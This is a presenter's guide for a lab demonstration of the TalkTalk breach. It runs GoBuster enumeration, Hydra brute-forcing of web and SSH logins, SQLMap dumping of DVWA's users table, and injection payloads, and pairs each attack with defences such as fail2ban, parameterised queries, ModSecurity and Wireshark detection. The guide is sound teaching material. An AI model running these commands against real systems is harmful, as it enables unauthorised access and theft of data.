# TalkTalk Data Breach — Practical Demonstration Guide
### Web Application Security | GoBuster · Hydra · SQLMap · Wireshark

---

> **⚠ Legal Notice:** All demonstrations below must be performed **only** in a controlled, isolated lab environment on systems you own or have explicit written permission to test. Attacking real systems without authorisation is a criminal offence under the Computer Misuse Act 1990 (UK) and equivalent legislation worldwide.

---

## Lab Setup (Do This First)

### Option A — Docker (Easiest, Recommended)
```bash
# Pull and run DVWA (Damn Vulnerable Web Application)
docker pull vulnerables/web-dvwa
docker run -d -p 80:80 vulnerables/web-dvwa

# Access at: http://localhost
# Login: admin / password
# Go to DVWA Security → Set to "Low"
# Then: Setup/Reset DB
```

### Option B — VirtualBox / VMware
- Download **Metasploitable 2** (free) — runs DVWA + other vulnerable services
- Set network adapter to "Host-Only" so it's isolated
- Attacker machine: Kali Linux (download from kali.org)

### Verify Your Environment
```
Kali Linux (Attacker) ←→ [Host-Only Network] ←→ DVWA / Metasploitable (Target)
```
Both machines should be able to ping each other. Confirm with:
```bash
ping <target-IP>
```

---

## PHASE 1 — GoBuster: Directory Enumeration (Reconnaissance)

**What it shows:** How attackers discover hidden pages, admin panels, and backup files — mirroring how the TalkTalk attackers identified the vulnerable CMS endpoint.

### Installation
```bash
# On Kali (usually pre-installed)
sudo apt update && sudo apt install gobuster -y

# Verify
gobuster version
```

### Demo Commands

**Basic directory scan:**
```bash
gobuster dir \
  -u http://<TARGET-IP>/dvwa/ \
  -w /usr/share/wordlists/dirb/common.txt \
  -t 20
```

**Extended scan — find PHP files and backups:**
```bash
gobuster dir \
  -u http://<TARGET-IP>/ \
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
  -x php,html,bak,txt,conf \
  -t 30 \
  -o gobuster_results.txt
```

**Expected output (show to audience):**
```
/index.php            (Status: 200)
/login.php            (Status: 200)
/admin/               (Status: 301)
/config/              (Status: 301)
/backup.bak           (Status: 200)  ← Attacker finds this!
/phpinfo.php          (Status: 200)  ← Sensitive info exposed
```

### 🎤 What to Say
> *"This is exactly what happened in the TalkTalk case. Attackers enumerated the web server and found the legacy Mura CMS component that was outdated and vulnerable. GoBuster found 37 hidden directories in under 2 minutes — that's how fast an attacker can map your application."*

### Defence — Show How to Block It
```bash
# In Apache config (.htaccess):
Options -Indexes          # Disables directory listing
# Use rate-limiting (fail2ban or mod_evasive) to block rapid requests
# A WAF like ModSecurity will detect rapid 404 patterns and block the IP
```

---

## PHASE 2 — Hydra: Authentication Bruteforce

**What it shows:** How weak passwords are cracked — relevant because stolen TalkTalk credentials were resold on the dark web and used in further attacks.

### Installation
```bash
# Pre-installed on Kali
hydra -h | head -5
```

### Demo Commands

**Bruteforce DVWA login (HTTP POST form):**
```bash
hydra -l admin \
  -P /usr/share/wordlists/rockyou.txt \
  http-post-form \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" \
  -V -t 16 -f
```
> `-f` stops on first success; `-V` shows verbose output (great for a live demo)

**SSH bruteforce (against Metasploitable):**
```bash
hydra -l msfadmin \
  -P /usr/share/wordlists/rockyou.txt \
  ssh://<TARGET-IP> \
  -t 4 -V
```

**Expected output:**
```
[80][http-post-form] host: 192.168.56.101  login: admin  password: password
1 of 1 target successfully completed, 1 valid password found
```

### 🎤 What to Say
> *"Hydra cracked the password 'password' in seconds because it's in the rockyou.txt wordlist — a file of 14 million real passwords leaked from breaches. TalkTalk customers whose credentials were stolen faced exactly this — their reused passwords being used to access other accounts."*

### Defence — Show How to Stop It
```bash
# Enable fail2ban — blocks IPs after N failed attempts
sudo apt install fail2ban -y
sudo systemctl start fail2ban

# Show the rule:
cat /etc/fail2ban/jail.conf | grep -A5 "maxretry"
# maxretry = 5  ← after 5 failures, IP is blocked for 10 minutes
```
> Also mention: MFA, CAPTCHA, account lockout policies, password managers.

---

## PHASE 3 — SQLMap: SQL Injection (The Core TalkTalk Attack)

**What it shows:** The actual attack vector used against TalkTalk — SQLi exploitation to extract database contents.

### Installation
```bash
# Pre-installed on Kali
sqlmap --version
```

### Setup DVWA for SQLi Demo
1. Open browser → `http://<TARGET-IP>/dvwa/`
2. Login with `admin / password`
3. Go to **DVWA Security** → Set to **Low**
4. Click **SQL Injection** in the left menu
5. Note the URL: `http://<TARGET>/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit`

### Demo Commands

**Step 1 — Test for vulnerability:**
```bash
sqlmap -u "http://<TARGET>/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=<your-session-id>; security=low" \
  --dbs \
  --batch
```

**Step 2 — List databases found:**
```
[*] dvwa
[*] information_schema
[*] mysql
```

**Step 3 — Dump the users table (the "TalkTalk moment"):**
```bash
sqlmap -u "http://<TARGET>/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=<your-session-id>; security=low" \
  -D dvwa -T users \
  --dump \
  --batch
```

**Expected output (show this — this is what TalkTalk's attackers saw):**
```
Database: dvwa
Table: users
+----+----------+---------+---------+-----------+
| id | first_name| last_name| user    | password  |
+----+----------+---------+---------+-----------+
| 1  | admin    | admin   | admin   | 5f4dcc3b5 |
| 2  | Gordon   | Brown   | gordonb | e99a18c4  |
+----+----------+---------+---------+-----------+
```

**Step 4 — Manual payload (explain what's happening):**
```
Normal: SELECT * FROM users WHERE id='1'

Injected: SELECT * FROM users WHERE id='' OR 1=1-- -
          (returns ALL rows — TalkTalk's 156,959 records)
```

### 🎤 What to Say
> *"In about 45 seconds, SQLMap identified the vulnerability, enumerated 3 databases, and dumped the entire users table with password hashes. This is what TalkTalk's attackers did — except they did it manually using basic tools. The only difference between this demo and the real attack is that we have permission."*

### Defence — The Fix (Most Important Part!)
**Show parameterised queries — the fix that would have stopped TalkTalk:**

```php
// VULNERABLE (what TalkTalk used):
$id = $_GET['id'];
$query = "SELECT * FROM users WHERE id = '$id'";   // ← SQLi risk!

// SECURE (parameterised query):
$stmt = $pdo->prepare("SELECT * FROM users WHERE id = ?");
$stmt->execute([$id]);                              // ← safe!
```

**Then enable DVWA's "High" security mode and re-run SQLMap:**
```bash
# Set DVWA Security to "High" in the browser
# Re-run same sqlmap command
# Show audience: "unable to detect or exploit..."
```
> This visually proves that a simple fix stops the attack completely.

---

## PHASE 4 — Wireshark: Traffic Analysis & Detection

**What it shows:** What SQL injection traffic looks like on the wire — how a properly configured IDS or SOC would detect the TalkTalk-style attack.

### Installation
```bash
sudo apt install wireshark -y
# During install, select "Yes" for non-root capture
```

### Demo Steps

**Step 1 — Start capture:**
```bash
sudo wireshark &
# Select your network interface (eth0, ens33, etc.)
# Click the shark fin (Start Capture)
```

Or via terminal:
```bash
sudo tcpdump -i eth0 -w talktalk_demo.pcap 'tcp port 80'
```

**Step 2 — Apply display filter for HTTP:**
```
# In Wireshark filter bar:
http.request.method == "GET" && http contains "SELECT"

# Or more broadly:
http
```

**Step 3 — Run the SQLMap attack again (from Phase 3)** while Wireshark captures.

**Step 4 — Show the audience the captured packets:**
- Right-click a suspicious packet → "Follow TCP Stream"
- Show the raw SQLi payloads in the HTTP requests:
```
GET /dvwa/vulnerabilities/sqli/?id=1 UNION SELECT NULL-- - HTTP/1.1
GET /dvwa/vulnerabilities/sqli/?id=1 UNION SELECT NULL,NULL-- - HTTP/1.1
GET /dvwa/vulnerabilities/sqli/?id=1 UNION SELECT NULL,NULL,NULL-- - HTTP/1.1
```

**Step 5 — Export & analyse:**
```bash
# Save capture
File → Export Specified Packets → talktalk_attack.pcap

# Show statistics
Statistics → HTTP → Requests  (see the flood of requests)
Statistics → Conversations     (see attacker IP sending 100s of requests)
```

### 🎤 What to Say
> *"This is what was missing from TalkTalk's environment — real-time monitoring. A SOC analyst watching this traffic would see hundreds of HTTP requests with SQL keywords in 60 seconds. That's a textbook indicator of SQLi enumeration. With proper IDS rules, an alert would have fired within minutes — not 18 hours later."*

### Show ModSecurity WAF Blocking the Attack
```bash
# Install ModSecurity on the target (DVWA server)
sudo apt install libapache2-mod-security2 -y
sudo cp /etc/modsecurity/modsecurity.conf-recommended /etc/modsecurity/modsecurity.conf
sudo sed -i 's/SecRuleEngine DetectionOnly/SecRuleEngine On/' /etc/modsecurity/modsecurity.conf
sudo systemctl restart apache2

# Now re-run SQLMap — it will fail!
# Show the WAF blocking the requests (403 Forbidden)
```

---

## Demo Script — Timing Guide

| Phase | Tool | Duration | Key Message |
|-------|------|----------|-------------|
| Setup | Docker/DVWA | 3 min | "Isolated lab environment" |
| Phase 1 | GoBuster | 3 min | "Attackers map before they strike" |
| Phase 2 | Hydra | 3 min | "Weak passwords are trivial to crack" |
| Phase 3 | SQLMap + Fix | 6 min | "SQLi steals data; parameterisation stops it" |
| Phase 4 | Wireshark + WAF | 4 min | "Detection and defence in action" |
| **Total** | | **~20 min** | |

---

## Talking Points for Q&A

**Q: Is this legal?**
> "Yes — we are attacking a virtual machine we set up ourselves, in an isolated network with no internet access. Ethical hacking requires explicit permission; we have it because we own this environment."

**Q: Why were the attackers teenagers?**
> "Because the tools are freely available and the vulnerability (SQLi) is so well-documented that almost anyone can exploit it with a tutorial. This is the scary part — sophisticated attacks are no longer needed when basic security hygiene is absent."

**Q: Would GDPR have changed the outcome?**
> "Yes significantly. GDPR (2018) requires breach notification within 72 hours and allows fines up to 4% of global turnover. TalkTalk's £400K fine under the 1998 DPA would have potentially been tens of millions under GDPR."

**Q: Is SQLi still a problem today?**
> "Absolutely. OWASP lists Injection attacks as #3 in their 2021 Top 10. Thousands of SQLi vulnerabilities are discovered every year, including in major platforms."

---

## Tools Reference Card

| Tool | Purpose | Install | Key Flag |
|------|---------|---------|---------|
| GoBuster | Directory enumeration | `apt install gobuster` | `-w wordlist -x extensions` |
| Hydra | Credential bruteforce | Pre-installed on Kali | `-l user -P passlist` |
| SQLMap | SQL injection | Pre-installed on Kali | `--dbs --dump --batch` |
| Wireshark | Packet capture/analysis | `apt install wireshark` | Filter: `http` |
| Fail2ban | Brute-force protection | `apt install fail2ban` | `maxretry = 5` |
| ModSecurity | WAF / SQLi blocking | `apt install libapache2-mod-security2` | `SecRuleEngine On` |

---

*Demonstration prepared for educational purposes — TalkTalk Data Breach Case Study*
*All activities performed in isolated lab environment on owned systems only*
